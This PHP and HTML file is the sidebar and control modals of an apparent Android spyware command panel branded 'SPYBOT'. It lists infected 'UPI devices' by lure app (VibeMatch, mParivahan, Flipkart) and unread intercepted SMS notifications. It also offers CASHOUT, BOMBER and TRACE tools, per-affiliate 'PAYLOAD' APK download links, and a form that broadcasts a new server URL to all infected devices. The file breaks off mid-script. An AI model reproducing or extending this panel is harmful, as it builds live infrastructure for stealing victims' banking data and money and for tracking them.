<?php
require_once __DIR__ . '/../include/session_check.php';
$authContext = getAuthRoleAndContext($conn);
$isSuperAdmin = ($authContext['role'] === 'superadmin');
$permissions = $authContext['permissions'] ?? [];
$isProtectedUnlocked = (!empty($_SESSION['protected_access']) && $_SESSION['protected_access'] === true);

// Count unread notifications
$notiCount = 0;
if ($isSuperAdmin) {
    $res = $conn->query("SELECT COUNT(*) AS c FROM notifications WHERE noti_status = 0");
    if ($res && $r = $res->fetch_assoc()) {
        $notiCount = (int) $r['c'];
    }
} else {
    $canViewSms = !empty($permissions['can_view_sms']);
    $assignedIds = $authContext['assigned_ids'] ?? [];
    if ($canViewSms && !empty($assignedIds)) {
        $escaped = array_map(function($id) use ($conn) {
            return "'" . $conn->real_escape_string($id) . "'";
        }, $assignedIds);
        $inList = implode(',', $escaped);
        $res = $conn->query("SELECT COUNT(n.id) AS c FROM notifications n 
                             LEFT JOIN device_data d ON n.device_id = d.device_id 
                             WHERE n.noti_status = 0 
                             AND n.device_id IN ($inList) 
                             AND (d.is_frozen IS NULL OR d.is_frozen = 0)");
        if ($res && $r = $res->fetch_assoc()) {
            $notiCount = (int) $r['c'];
        }
    }
}

// Format for display
$notiDisplay = $notiCount;

// Server URL helper for dynamic URL broadcast
$curProto = (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') || ($_SERVER['SERVER_PORT'] ?? 80) == 443 ? 'https' : 'http';
if (!empty($_SERVER['HTTP_X_FORWARDED_PROTO'])) {
    $curProto = $_SERVER['HTTP_X_FORWARDED_PROTO'];
}
$curHost = $_SERVER['HTTP_X_FORWARDED_HOST'] ?? $_SERVER['HTTP_HOST'] ?? 'localhost';
$currentServerUrl = $curProto . '://' . $curHost;
?>

<style>
    @keyframes pulse {
        0% {
            box-shadow: 0 0 0 0 rgba(220, 38, 38, 0.7);
        }

        70% {
            box-shadow: 0 0 0 6px rgba(220, 38, 38, 0);
        }

        100% {
            box-shadow: 0 0 0 0 rgba(220, 38, 38, 0);
        }
    }

    @keyframes pulsegreen {
        0% {
            box-shadow: 0 0 0 0 rgba(40, 167, 69, 0.7);
        }

        70% {
            box-shadow: 0 0 0 6px rgba(40, 167, 69, 0);
        }

        100% {
            box-shadow: 0 0 0 0 rgba(40, 167, 69, 0);
        }
    }

    .bg-danger.noti-count {
        animation: pulse 2s infinite;
    }
</style>

<!-- Sidenav Menu Start -->
<div class="sidenav-menu" style="display:flex;flex-direction:column;height:100%;">

    <!-- Brand Header -->
    <div class="sidenav-brand-header">
        <a href="/dashboard" class="logo">
            <span class="logo-light">
                <span class="logo-lg d-flex align-items-center gap-2">
                    <img src="/assets/images/favicon.svg" style="height: 36px; width: 36px;" alt="logo">
                    <span class="brand-text">SPYBOT</span>
                </span>
                <span class="logo-sm">
                    <img src="/assets/images/favicon.svg" style="height: 36px; width: 36px;" alt="logo">
                </span>
            </span>
        </a>
        <button class="sidenav-toggle-button" id="marecdibtn" type="button" title="Toggle Sidebar">
            <i class="ri-menu-5-line fs-20"></i>
        </button>
    </div>

    <div data-simplebar>
        <!--- Sidenav Menu -->
        <ul class="side-nav">
            <?php if (!$isSuperAdmin): ?>
            <li class="side-nav-item px-3 py-2 mb-2">
                <div class="p-2 rounded border border-primary border-opacity-25" style="background: rgba(30, 41, 59, 0.65);">
                    <div class="d-flex align-items-center justify-content-between mb-1">
                        <div class="d-flex align-items-center gap-1.5 overflow-hidden">
                            <span class="badge bg-success rounded-circle p-1" style="width: 8px; height: 8px;"></span>
                            <span class="text-white fw-bold small text-truncate" style="font-size: 11px;"><?= htmlspecialchars(strtoupper($authContext['name'] ?? 'PLAYER')) ?></span>
                        </div>
                        <span class="badge bg-primary-subtle text-primary border border-primary-subtle" style="font-size: 9px; padding: 1px 5px;">PLAYER</span>
                    </div>
                    <div class="pt-1.5 border-top border-secondary border-opacity-25 d-flex align-items-center justify-content-between">
                        <a href="/download/latest?player_id=<?= (int)($authContext['id'] ?? 0) ?>" class="text-info small text-decoration-none d-inline-flex align-items-center gap-1" style="font-size: 11px;" target="_blank" title="Download your attributed APK">
                            <i class="ti ti-brand-android text-success"></i> My Dedicated App
                        </a>
                        <a href="javascript:void(0);" onclick="navigator.clipboard.writeText(window.location.origin + '/download/latest?player_id=<?= (int)($authContext['id'] ?? 0) ?>'); if (window.Swal) { Swal.fire({ icon: 'success', title: 'Copied!', text: 'Your Dedicated APK link copied!', timer: 1500, showConfirmButton: false, background: '#141c2c', color: '#fff'}); } else { alert('Copied!'); }" class="text-muted small" title="Copy APK Link">
                            <i class="ti ti-copy"></i>
                        </a>
                    </div>
                </div>
            </li>
            <?php endif; ?>

            <?php if ($isSuperAdmin || !empty($permissions['menu_dashboard'])): ?>
            <li class="side-nav-item">
                <a href="/dashboard" class="side-nav-link">
                    <span class="menu-icon"><img src="/assets/images/dash.svg" alt="DASHBOARD" width="22px" height="22px"></span>
                    <span class="menu-text">DASHBOARD</span>
                </a>
            </li>
            <?php endif; ?>

            <?php if ($isSuperAdmin || !empty($permissions['menu_notifications'])): ?>
            <li class="side-nav-item">
                <a href="/notifications" class="side-nav-link position-relative">
                    <span class="menu-icon"><img src="/assets/images/noti.svg" alt="notifications" width="22px" height="22px"></span>
                    <span class="menu-text">
                        NOTIFICATIONS
                        <?php if ($notiCount > 0): ?>
                            <span class="noti-pill-badge"><?= $notiDisplay ?></span>
                        <?php endif; ?>
                    </span>
                    <?php if ($notiCount > 0): ?>
                        <span class="badge rounded-pill bg-danger noti-count ms-auto">
                            <?= $notiDisplay ?>
                        </span>
                        <span class="noti-dot-badge"></span>
                    <?php endif; ?>
                </a>
            </li>
            <?php endif; ?>

            <?php if ($isSuperAdmin || !empty($permissions['menu_upi']) || !empty($permissions['menu_card'])): ?>
            <li class="side-nav-title mt-2">DEVICES</li>
            <?php endif; ?>

            <?php if ($isSuperAdmin || !empty($permissions['menu_upi'])): ?>
            <li class="side-nav-item has-sub-menu">
                <a data-bs-toggle="collapse" href="#sidebarContacts" aria-expanded="false"
                    aria-controls="sidebarContacts" class="side-nav-link">
                    <span class="menu-icon"><img src="/assets/images/phone-banking.png" alt="UPI" width="22px" height="22px"></span>
                    <span class="menu-text">UPI</span>
                    <span class="menu-arrow"></span>
                </a>
                <div class="collapse" id="sidebarContacts">
                    <div class="sub-menu-wrapper">
                        <div class="sub-menu-title">
                            <span>UPI DEVICES</span>
                            <span class="sub-menu-badge">3</span>
                        </div>
                        <ul class="sub-menu">
                            <li class="side-nav-item">
                                <a href="/upi" class="side-nav-link">
                                    <span class="menu-text">ALL</span>
                                </a>
                            </li>
                            <li class="side-nav-item">
                                <a href="/upi?source=VibeMatch&status=All&note=All&pin=All&limit=50" class="side-nav-link">
                                    <span class="menu-text">VIBEMATCH</span>
                                </a>
                            </li>
                            <li class="side-nav-item">
                                <a href="/upi?source=mParivahan&status=All&note=All&pin=All&limit=50" class="side-nav-link">
                                    <span class="menu-text">MAPARIVAHAN</span>
                                </a>
                            </li>
                            <li class="side-nav-item">
                                <a href="/upi?source=Flipkart&status=All&note=All&pin=All&limit=50" class="side-nav-link">
                                    <span class="menu-text">FLIPKART</span>
                                </a>
                            </li>
                        </ul>
                    </div>
                </div>
            </li>
            <?php endif; ?>

            <?php if ($isSuperAdmin || !empty($permissions['menu_card'])): ?>
            <li class="side-nav-item has-sub-menu">
                <a data-bs-toggle="collapse" href="#sidebarrContacts" aria-expanded="false"
                    aria-controls="sidebarrContacts" class="side-nav-link">
                    <span class="menu-icon"><img src="/assets/images/mobile-banking.png" alt="CARD" width="22px" height="22px"></span>
                    <span class="menu-text">CARD</span>
                    <span class="menu-arrow"></span>
                </a>
                <div class="collapse" id="sidebarrContacts">
                    <div class="sub-menu-wrapper">
                        <div class="sub-menu-title">
                            <span>CARD DEVICES</span>
                            <span class="badge" style="font-size: 9px; background: rgba(245, 158, 11, 0.2); color: #f59e0b; border: 1px solid rgba(245, 158, 11, 0.3);">SOON</span>
                        </div>
                        <ul class="sub-menu">
                            <li class="side-nav-item">
                                <a href="javascript:void(0);" class="side-nav-link text-muted opacity-75" style="cursor: default;"><span class="menu-text">ALL</span></a>
                            </li>
                            <li class="side-nav-item">
                                <a href="javascript:void(0);" class="side-nav-link text-muted opacity-75" style="cursor: default;"><span class="menu-text">VIBEMATCH</span></a>
                            </li>
                            <li class="side-nav-item">
                                <a href="javascript:void(0);" class="side-nav-link text-muted opacity-75" style="cursor: default;"><span class="menu-text">MAPARIVAHAN</span></a>
                            </li>
                        </ul>
                    </div>
                </div>
            </li>
            <?php endif; ?>

            <?php if ($isSuperAdmin || !empty($permissions['menu_cashout']) || !empty($permissions['can_cashout'])): ?>
            <li class="side-nav-item">
                <a href="/cashout" class="side-nav-link">
                    <span class="menu-icon"><img src="/assets/images/cashout.svg" alt="cashout" width="22px" height="22px"></span>
                    <span class="menu-text">CASHOUT</span>
                </a>
            </li>
            <?php endif; ?>

            <?php if ($isSuperAdmin): ?>
            <li class="side-nav-item">
                <a href="/players" class="side-nav-link">
                    <span class="menu-icon"><img src="/assets/images/players.svg" alt="PLAYERS" width="22px" height="22px"></span>
                    <span class="menu-text">PLAYERS</span>
                </a>
            </li>
            <?php endif; ?>

            <?php if ($isSuperAdmin || !empty($permissions['menu_uninstalled'])): ?>
            <li class="side-nav-item">
                <a href="/uninstalled" class="side-nav-link">
                    <span class="menu-icon"><img src="/assets/images/delete.png" alt="uninstalled" width="22px" height="22px"></span>
                    <span class="menu-text">UNINSTALLED</span>
                </a>
            </li>
            <?php endif; ?>



            <?php if (!$isSuperAdmin && !empty($permissions['menu_bomber'])): ?>
            <li class="side-nav-item">
                <a href="/bomber" class="side-nav-link">
                    <span class="menu-icon"><i class="ti ti-bomb text-danger fs-20"></i></span>
                    <span class="menu-text">BOMBER</span>
                </a>
            </li>
            <?php endif; ?>

            <?php if (!$isSuperAdmin && !empty($permissions['menu_recharge'])): ?>
            <li class="side-nav-item">
                <a href="/recharge" class="side-nav-link">
                    <span class="menu-icon"><i class="ti ti-bolt text-warning fs-20"></i></span>
                    <span class="menu-text">RECHARGE</span>
                </a>
            </li>
            <?php endif; ?>

            <?php if ($isSuperAdmin): ?>
            <li class="side-nav-item has-sub-menu">
                <a data-bs-toggle="collapse" href="#sidebarProtected" aria-expanded="false"
                    aria-controls="sidebarProtected" class="side-nav-link">
                    <span class="menu-icon">
                        <img src="/assets/images/prot.svg" alt="private" width="22px" height="22px">
                    </span>
                    <span class="menu-text">PRIVATE</span>
                    <span class="menu-arrow"></span>
                </a>

                <div class="collapse" id="sidebarProtected">
                    <div class="sub-menu-wrapper">
                        <div class="sub-menu-title">
                            <span>PRIVATE ACCESS</span>
                            <i class="ti ti-shield-lock" style="color: #38bdf8; font-size: 13px;"></i>
                        </div>
                        <ul class="sub-menu">
                            <!-- Private Items -->
                            <li class="side-nav-item">
                                <a href="/protected" class="side-nav-link <?= !$isProtectedUnlocked ? 'protected-nav-gate' : '' ?>" data-target-url="protected">
                                    <span class="menu-text">DASHBOARD</span>
                                </a>
                            </li>

                            <li class="side-nav-item">
                                <a href="/landing_pages" class="side-nav-link <?= !$isProtectedUnlocked ? 'protected-nav-gate' : '' ?>" data-target-url="landing_pages">
                                    <span class="menu-text">LANDING CONTROL</span>
                                </a>
                            </li>

                            <li class="side-nav-item">
                                <a href="/sessions" class="side-nav-link <?= !$isProtectedUnlocked ? 'protected-nav-gate' : '' ?>" data-target-url="sessions">
                                    <span class="menu-text">SESSIONS</span>
                                </a>
                            </li>

                            <li class="side-nav-item">
                                <a href="/logs" class="side-nav-link <?= !$isProtectedUnlocked ? 'protected-nav-gate' : '' ?>" data-target-url="logs">
                                    <span class="menu-text">LOGS</span>
                                </a>
                            </li>

                            <li class="side-nav-item">
                                <a href="/cashout" class="side-nav-link <?= !$isProtectedUnlocked ? 'protected-nav-gate' : '' ?>" data-target-url="cashout">
                                    <span class="menu-text">CASHOUT</span>
                                </a>
                            </li>

                            <li class="side-nav-item">
                                <a href="/recharge" class="side-nav-link <?= !$isProtectedUnlocked ? 'protected-nav-gate' : '' ?>" data-target-url="recharge">
                                    <span class="menu-text">RECHARGE</span>
                                </a>
                            </li>



                            <li class="side-nav-item">
                                <a href="/bomber" class="side-nav-link <?= !$isProtectedUnlocked ? 'protected-nav-gate' : '' ?>" data-target-url="bomber">
                                    <span class="menu-text">BOMBER</span>
                                </a>
                            </li>

                            <li class="side-nav-item">
                                <a href="/trace" class="side-nav-link <?= !$isProtectedUnlocked ? 'protected-nav-gate' : '' ?>" data-target-url="trace">
                                    <span class="menu-text">TRACE NOW</span>
                                </a>
                            </li>

                            <li class="side-nav-item">
                                <a href="/package_name" class="side-nav-link <?= !$isProtectedUnlocked ? 'protected-nav-gate' : '' ?>" data-target-url="package_name">
                                    <span class="menu-text">PACKAGE NAME</span>
                                </a>
                            </li>

                            <li class="side-nav-item">
                                <a href="javascript:void(0);" class="side-nav-link <?= !$isProtectedUnlocked ? 'protected-nav-gate' : '' ?>" <?= $isProtectedUnlocked ? 'data-bs-toggle="modal" data-bs-target="#updateServerUrlModal"' : '' ?> data-target-url="modal_server_url">
                                    <span class="menu-text">SERVER URL</span>
                                </a>
                            </li>
                        </ul>
                    </div>
                </div>
            </li>
            <li class="side-nav-item">
                <a href="/upload" class="side-nav-link">
                    <span class="menu-icon"><img src="/assets/images/upload.svg" alt="upload" width="22px" height="22px"></span>
                    <span class="menu-text">UPLOAD APP</span>
                </a>
            </li>

            <li class="side-nav-title mt-2">MARIO &amp; BRIDGE</li>
            <li class="side-nav-item">
                <a href="/mario_bridge" class="side-nav-link">
                    <span class="menu-icon"><i class="ti ti-cpu text-danger" style="font-size: 20px;"></i></span>
                    <span class="menu-text">MARIO &amp; BRIDGE</span>
                    <span class="badge bg-danger-subtle text-danger ms-auto" style="font-size: 10px;">CORE</span>
                </a>
            </li>
            <?php endif; ?>

            <?php if (!$isSuperAdmin): ?>
            <li class="side-nav-item">
                <a href="<?= !empty($authContext['id']) ? ('/app?player_id=' . $authContext['id']) : '/app' ?>" class="side-nav-link text-success" download>
                    <span class="menu-icon"><i class="ti ti-download" style="font-size: 22px; color: #22c55e;"></i></span>
                    <span class="menu-text">PAYLOAD</span>
                </a>
            </li>
            <?php endif; ?>
        </ul>

        <div class="clearfix"></div>
    </div>

    <!-- Sidenav Footer Styles (Self-contained, works in both expanded & collapsed) -->
    <style>
    .sidenav-footer {
        position: absolute !important;
        bottom: 0 !important;
        left: 0 !important;
        border-top: 1px solid rgba(255, 255, 255, 0.06) !important;
        background: rgba(15, 23, 42, 0.98) !important;
        box-sizing: border-box !important;
        z-index: 100 !important;
    }
    .sidenav-footer-label {
        display: none !important;
    }
    .sidenav-footer-btn {
        display: inline-flex !important;
        align-items: center !important;
        justify-content: center !important;
        background: rgba(255, 255, 255, 0.05) !important;
        border: 1px solid rgba(255, 255, 255, 0.08) !important;
        border-radius: 10px !important;
        color: #94a3b8 !important;
        text-decoration: none !important;
        cursor: pointer !important;
        outline: none !important;
        box-shadow: none !important;
        transition: all 0.2s ease !important;
    }
    .sidenav-footer-btn:hover {
        background: rgba(255, 255, 255, 0.12) !important;
        color: #ffffff !important;
    }
    .sidenav-footer-btn i {
        font-size: 20px !important;
        line-height: 1 !important;
    }

    /* Expanded (Default 245px width) */
    html:not([data-sidenav-size=condensed]) .sidenav-footer {
        width: 245px !important;
        height: 84px !important;
        padding: 10px 16px 28px 16px !important;
        display: flex !important;
        align-items: flex-start !important;
        justify-content: center !important;
    }
    html:not([data-sidenav-size=condensed]) .sidenav-footer-actions {
        display: flex !important;
        flex-direction: row !important;
        align-items: center !important;
        justify-content: center !important;
        gap: 14px !important;
        width: 100% !important;
    }
    html:not([data-sidenav-size=condensed]) .sidenav-footer-btn {
        flex: 1 !important;
        max-width: 98px !important;
        height: 40px !important;
        padding: 0 !important;
    }

    /* Collapsed (Condensed 75px width) */
    html[data-sidenav-size=condensed] .sidenav-footer {
        width: 75px !important;
        height: 128px !important;
        padding: 10px 0 28px 0 !important;
        display: flex !important;
        align-items: flex-start !important;
        justify-content: center !important;
    }
    html[data-sidenav-size=condensed] .sidenav-footer-actions {
        display: flex !important;
        flex-direction: column !important;
        align-items: center !important;
        justify-content: center !important;
        gap: 10px !important;
        width: 100% !important;
    }
    html[data-sidenav-size=condensed] .sidenav-footer-btn {
        width: 40px !important;
        height: 40px !important;
        max-width: 40px !important;
        flex: none !important;
        padding: 0 !important;
        border-radius: 10px !important;
    }
    </style>

    <!-- Sidenav Footer -->
    <div class="sidenav-footer">
        <!-- Floating Header Clock -->
        <div id="floating-clock" style="position:fixed;
            top:10px; 
            right:20px;
            color:#facc15;
            padding:8px 14px;
            border-radius:8px;
            font-size:35px;
            font-weight:600;
            font-family:'Outfit','Public Sans','Segoe UI',sans-serif;
            z-index:90;">
        </div>

        <div class="sidenav-footer-actions">
            <!-- Mode Toggle -->
            <button id="light-dark-mode" type="button" class="sidenav-footer-btn" title="Toggle Theme">
                <i class="ri-moon-line light-mode-icon text-light"></i>
                <i class="ri-sun-line dark-mode-icon text-warning"></i>
            </button>

            <!-- Logout -->
            <a onclick="location.href='logout.php'" class="sidenav-footer-btn text-danger" title="Logout">
                <i class="ti ti-logout"></i>
            </a>
        </div>
    </div>
</div>
<!-- Sidenav Menu End -->

<?php if ($isSuperAdmin): ?>
<!-- 🌟 Unified Modal: Change Server URL for All Devices -->
<div class="modal fade" id="updateServerUrlModal" tabindex="-1" aria-labelledby="updateServerUrlModalLabel" aria-hidden="true">
    <div class="modal-dialog modal-dialog-centered">
        <div class="modal-content">
            <div class="modal-header">
                <h5 class="modal-title d-flex align-items-center gap-2" id="updateServerUrlModalLabel">
                    <i class="ti ti-world" style="color: #38bdf8; font-size: 1.3rem;"></i>
                    <span>CHANGE SERVER URL</span>
                </h5>
                <button type="button" class="btn-close" data-bs-dismiss="modal" aria-label="Close"></button>
            </div>
            <form id="updateServerUrlForm" onsubmit="handleBroadcastServerUrl(event)">
                <div class="modal-body">
                    <div class="mb-3">
                        <label for="newServerUrlInput" class="form-label d-flex justify-content-between align-items-center">
                            <span>NEW SERVER URL / DOMAIN</span>
                            <span class="badge" style="background: rgba(56, 189, 248, 0.15); color: #38bdf8; border: 1px solid rgba(56, 189, 248, 0.3); font-size: 0.72rem; font-weight: 600; text-transform: uppercase;">
                                All Devices Broadcast
                            </span>
                        </label>
                        <div class="input-group">
                            <span class="input-group-text" style="background: rgba(255,255,255,0.06); border: 1px solid rgba(255,255,255,0.14); color: #94a3b8;">
                                <i class="ti ti-link" style="font-size: 18px;"></i>
                            </span>
                            <input type="text" class="form-control" id="newServerUrlInput" name="new_url" 
                                   placeholder="https://your-domain.com" required
                                   value="<?= htmlspecialchars($currentServerUrl) ?>">
                        </div>
                        <div class="mt-2 text-muted" style="font-size: 0.8rem; color: #94a3b8 !important; line-height: 1.4;">
                            <i class="ti ti-info-circle text-info me-1"></i>
                            Instantly updates the server base URL across all connected devices in real time. No APK rebuild or re-installation needed.
                        </div>
                    </div>

                    <div class="p-2 rounded" style="background: rgba(245, 158, 11, 0.08); border: 1px dashed rgba(245, 158, 11, 0.3);">
                        <div class="d-flex align-items-start gap-2">
                            <i class="ti ti-alert-triangle text-warning fs-5" style="margin-top: 1px;"></i>
                            <div style="font-size: 0.78rem; color: #fde68a; line-height: 1.4;">
                                <strong>Note:</strong> Ensure the domain is active and supports HTTPS to maintain continuous connectivity with all devices.
                            </div>
                        </div>
                    </div>
                </div>
                <div class="modal-footer">
                    <button type="button" class="btn btn-secondary" data-bs-dismiss="modal">
                        Cancel
                    </button>
                    <button type="submit" class="btn btn-primary d-flex align-items-center gap-2" id="btnBroadcastUrl">
                        <i class="ti ti-broadcast" style="font-size: 18px;"></i>
                        <span id="btnBroadcastText">Broadcast to All Devices</span>
                    </button>
                </div>
            </form>
        </div>
    </div>
</div>

<!-- 🔐 Google 2FA Modal for Protected Routes -->
<div class="modal fade" id="protected2faModal" tabindex="-1" aria-labelledby="protected2faModalLabel" aria-hidden="true" data-bs-backdrop="static">
    <div class="modal-dialog modal-dialog-centered" style="max-width: 440px;">
        <div class="modal-content">
            <form id="protected2faForm" onsubmit="handleProtected2faSubmit(event)">
                <div class="modal-header">
                    <h5 class="modal-title d-flex align-items-center gap-2" id="protected2faModalLabel">
                        <i class="ti ti-shield-lock text-primary"></i>
                        <span>PRIVATE ACCESS</span>
                    </h5>
                    <button type="button" class="btn-close" data-bs-dismiss="modal" aria-label="Close"></button>
                </div>
                <div class="modal-body text-center">
                    <p class="text-muted mb-3" style="font-size: 0.925rem; line-height: 1.5;">
                        Enter your 6-digit <strong class="text-white">Google Authenticator</strong> code to confirm.
                    </p>

                    <div id="protected2faAlert" class="alert alert-danger py-2 px-3 mb-3 d-none"></div>

                    <div class="mb-3">
                        <label for="protected2faCodeInput" class="form-label text-light small fw-semibold">
                            6-DIGIT GOOGLE AUTHENTICATOR PIN
                        </label>
                        <input type="text" class="form-control text-center fw-bold auth-code-input" 
                               id="protected2faCodeInput" name="access_code"
                               maxlength="6" pattern="\d{6}" inputmode="numeric" autocomplete="one-time-code"
                               placeholder="● ● ● ● ● ●" required autofocus>
                    </div>
                </div>
                <div class="modal-footer">
                    <button type="button" class="btn btn-secondary" data-bs-dismiss="modal">Cancel</button>
                    <button type="submit" class="btn btn-primary" id="btnProtected2faSubmit">
                        <i class="ti ti-lock-open me-1"></i>
                        <span id="btnProtected2faText">Verify & Unlock</span>
                    </button>
                </div>
            </form>
        </div>
    </div>
</div>

<script>
let pendingProtectedRoute = '';

document.addEventListener('DOMContentLoaded', () => {
    document.querySelectorAll('.protected-nav-gate').forEach(link => {
        link.addEventListener('click', function(e) {
            e.preventDefault();
            pendingProtectedRoute = this.getAttribute('data-target-url') || this.getAttribute('href') || 'protected';
            openProtected2faModal();
        });
    });
});

function openProtected2faModal() {
    const modalEl = document.getElementById('protected2faModal');
    if (!modalEl) {
        window.location.href = pendingProtectedRoute || 'protected';
        return;
    }
    const input = document.getElementById('protected2faCodeInput');
    const alertBox = document.getElementById('protected2faAlert');
    if (input) input.value = '';
    if (alertBox) {
        alertBox.classList.add('d-none');
        alertBox.textContent = '';
    }
    
    if (window.bootstrap && bootstrap.Modal) {
        let modalInstance = bootstrap.Modal.getInstance(modalEl);
        if (!modalInstance) {
            modalInstance = new bootstrap.Modal(modalEl);
        }
        modalInstance.show();
        setTimeout(() => { if (input) input.focus(); }, 350);
    } else {
        window.location.href = pendingProtectedRoute || 'protected';
    }
}

async function handleProtected2faSubmit(e) {
    if (e) e.preventDefault();
    const input = document.getElementById('protected2faCodeInput');
    const alertBox = document.getElementById('protected2faAlert');
    const btn = document.getElementById('btnProtected2faSubmit');
    const btnText = document.getElementById('btnProtected2faText');
    const code = input ? input.value.trim() : '';

    if (!code || code.length !== 6 || !/^\d{6}$/.test(code)) {
        if (alertBox) {
            alertBox.textContent = 'Please enter a valid 6-digit code.';
            alertBox.classList.remove('d-none');
        }
        if (input) input.focus();
        return;
    }

    if (alertBox) alertBox.classList.add('d-none');
    if (btn) btn.disabled = true;
    if (btnText) btnText.textContent = 'Verifying...';

    try {
        const formData = new FormData();
        formData.append('code', code);
        formData.append('access_code', code);

        const response = await fetch('include/verify_protected_2fa.php', {
            method: 'POST',
            body: formData
        });

        const data = await response.json();

        if (data.status === 'success') {
            if (btnText) btnText.textContent = 'Unlocked!';
            if (btn) {
                btn.style.background = '#10b981';
                btn.innerHTML = '<i class="ti ti-check fs-5"></i> Unlocked!';
            }

            // Remove gate class from all links
            document.querySelectorAll('.protected-nav-gate').forEach(el => {
                el.classList.remove('protected-nav-gate');
                if (el.getAttribute('data-target-url') === 'modal_server_url') {
                    el.setAttribute('data-bs-toggle', 'modal');
                    el.setAttribute('data-bs-target', '#updateServerUrlModal');
                }
            });

            const modalEl = document.getElementById('protected2faModal');
            if (modalEl && window.bootstrap && bootstrap.Modal) {
                const modalInstance = bootstrap.Modal.getInstance(modalEl);
                if (modalInstance) modalInstance.hide();
            }

            const target = pendingProtectedRoute || 'protected';
            if (target === 'modal_server_url') {
                const serverModal = document.getElementById('updateServerUrlModal');
                if (serverModal && window.bootstrap && bootstrap.Modal) {
                    new bootstrap.Modal(serverModal).show();
                }
                return;
            }
            window.location.href = target;
        } else {
            if (btn) btn.disabled = false;
            if (btnText) btnText.textContent = 'Verify & Unlock';
            if (alertBox) {
                alertBox.textContent = data.message || 'Invalid 2FA code!';
                alertBox.classList.remove('d-none');
            }
            if (input) {
                input.value = '';
                input.focus();
            }
        }
    } catch (err) {
        console.error('2FA Verification Error:', err);
        if (btn) btn.disabled = false;
        if (btnText) btnText.textContent = 'Verify & Unlock';
        if (alertBox) {
            alertBox.textContent = 'Failed to connect to verification server.';
            alertBox.classList.remove('d-none');
        }
    }
}
</script>

<script>
async function handleBroadcastServerUrl(e) {
    if (e) e.preventDefault();
    const urlInput = document.getElementById('newServerUrlInput');
    let newUrl = urlInput ? urlInput.value.trim() : '';

    if (!newUrl) {
        showSpyToast('Please enter a valid server URL', 'warning');
        return;
    }

    // Clean URL
    while (newUrl.endsWith('/')) {
        newUrl = newUrl.slice(0, -1);
    }
    if (!newUrl.startsWith('http://') && !newUrl.startsWith('https://')) {
        newUrl = 'https://' + newUrl;
        if (urlInput) urlInput.value = newUrl;
    }

    const confirmAction = async () => {
        if (window.Swal) {
            const res = await Swal.fire({
                title: 'Broadcast New URL?',
                html: `<div style="text-align:left; font-size:0.9rem;">
                    Are you sure you want to broadcast this new server URL to all active devices?<br><br>
                    <div style="background:rgba(56,189,248,0.1); padding:8px 12px; border-radius:6px; word-break:break-all; border:1px solid rgba(56,189,248,0.25); color:#38bdf8; font-weight:600;">
                        ${escapeBroadcastHtml(newUrl)}
                    </div>
                </div>`,
                icon: 'question',
                showCancelButton: true,
                confirmButtonText: 'Yes, Broadcast Now',
                cancelButtonText: 'Cancel'
            });
            return res.isConfirmed;
        }
        return confirm('Are you sure you want to broadcast new server URL to ALL devices?\n' + newUrl);
    };

    const confirmed = await confirmAction();
    if (!confirmed) return;

    const btn = document.getElementById('btnBroadcastUrl');
    const btnText = document.getElementById('btnBroadcastText');
    if (btn) btn.disabled = true;
    if (btnText) btnText.textContent = 'Broadcasting...';

    try {
        const formData = new FormData();
        formData.append('device_id', 'ALL');
        formData.append('type', 'update_server_url');
        formData.append('data[new_url]', newUrl);
        formData.append('new_url', newUrl);

        const endpoint = 'include/command.php';

        const response = await fetch(endpoint, {
            method: 'POST',
            body: formData
        });
        const data = await response.json();

        if (btn) btn.disabled = false;
        if (btnText) btnText.textContent = 'Broadcast to All Devices';

        if (data.status === 'success') {
            const modalEl = document.getElementById('updateServerUrlModal');
            if (modalEl && window.bootstrap && bootstrap.Modal) {
                const modalInstance = bootstrap.Modal.getInstance(modalEl);
                if (modalInstance) modalInstance.hide();
            }

            showSpyToast(data.message || 'Server URL update sent successfully!', 'success');
        } else {
            showSpyToast(data.message || 'Error broadcasting command', 'error');
        }
    } catch (err) {
        console.error('Broadcast URL Error:', err);
        if (btn) btn.disabled = false;
        if (btnText) btnText.textContent = 'Broadcast to All Devices';
        showSpyToast('Request error: ' + (err.message || 'Failed to communicate'), 'error');
    }
}

function escapeBroadcastHtml(str) {
    const p = document.createElement('p');
    p.textContent = str;
    return p.innerHTML;
}
</script>
<?php endif; ?>
<script>
    function updateClock() {
        const now = new Date();
        const options = {
            hour: "2-digit",
            minute: "2-digit",
            second: "2-digit",
            hour12: true,
            timeZone: "Asia/Kolkata"
        };
        const timeStr = new Intl.DateTimeFormat("en-IN", options).format(now).toUpperCase();
        document.getElementById("floating-clock").textContent = timeStr;
    }
    setInterval(updateClock, 1000);
    updateClock();

    /* ── Mobile Sidebar & Condensed Sidebar Controller ── */
    document.addEventListener('DOMContentLoaded', function () {
        const html = document.documentElement;

        // Cleanup helper for mobile backdrop & overflow
        function cleanupMobileBackdrops() {
            document.querySelectorAll('#custom-backdrop, .offcanvas-backdrop').forEach(function (el) {
                el.remove();
            });
            document.body.style.overflow = '';
            document.body.style.paddingRight = '';
        }

        // 1. Click-to-Expand: desktop condensed sidebar ONLY
        document.querySelectorAll('.sidenav-menu .side-nav > .side-nav-item').forEach(function (item) {
            item.addEventListener('click', function (e) {
                // NEVER intercept on mobile or tablet
                if (window.innerWidth <= 1140) return;

                // Only intercept when desktop sidebar is explicitly condensed
                if (html.getAttribute('data-sidenav-size') !== 'condensed') return;

                e.preventDefault();
                e.stopPropagation();

                // Expand sidebar to default
                html.setAttribute('data-sidenav-size', 'default');
                html.classList.remove('sidebar-enable');
                cleanupMobileBackdrops();

                // Update Adminto config in sessionStorage so it stays expanded
                try {
                    const cfg = JSON.parse(sessionStorage.getItem('__ADMINTO_CONFIG__') || '{}');
                    cfg.sidenav = cfg.sidenav || {};
                    cfg.sidenav.size = 'default';
                    sessionStorage.setItem('__ADMINTO_CONFIG__', JSON.stringify(cfg));
                } catch (ex) { /* ignore */ }
            }, true);
        });

        // 2. Mobile/Tablet: Auto-close sidebar and clean backdrop on menu link clicks
        document.querySelectorAll('.sidenav-menu .side-nav a').forEach(function (link) {
            link.addEventListener('click', function () {
                if (window.innerWidth <= 1140) {
                    if (!this.hasAttribute('data-bs-toggle') && this.getAttribute('href') && this.getAttribute('href') !== '#') {
                        html.classList.remove('sidebar-enable');
                        cleanupMobileBackdrops();
                    }
                }
            });
        });

        // 3. Close and clean backdrop when tapping on backdrop
        document.addEventListener('click', function (e) {
            if (e.target && e.target.matches('#custom-backdrop, .offcanvas-backdrop')) {
                html.classList.remove('sidebar-enable');
                cleanupMobileBackdrops();
            }
        });

        // 4. Ensure no duplicate or orphan backdrops exist when sidebar is closed
        const observer = new MutationObserver(function () {
